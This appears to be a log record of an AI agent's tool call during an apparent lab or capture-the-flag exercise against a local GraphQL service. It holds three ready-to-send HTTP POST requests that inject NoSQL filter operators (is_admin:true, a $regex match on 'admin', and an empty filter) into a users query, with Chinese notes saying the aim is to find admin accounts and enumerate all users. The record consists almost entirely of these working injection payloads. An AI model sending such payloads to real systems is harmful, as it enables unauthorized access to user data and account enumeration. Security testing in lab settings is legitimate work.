# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"inject_is_admin_true","params":{"body":"{\"query\": \"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 is_admin:true 覆盖过滤器查询 admin 用户","tool_name":"do_http_request"},{"identifier":"inject_username_regex","params":{"body":"{\"query\": \"query { users(search: \\\"{\\\\\\\"username\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"admin\\\\\\\"}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 username 正则匹配 admin 用户","tool_name":"do_http_request"},{"identifier":"inject_no_filter","params":{"body":"{\"query\": \"query { users(search: \\\"{}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"空过滤器枚举全部用户作为对照","tool_name":"do_http_request"}],"identifier":"nosql_injection_variants"}
```

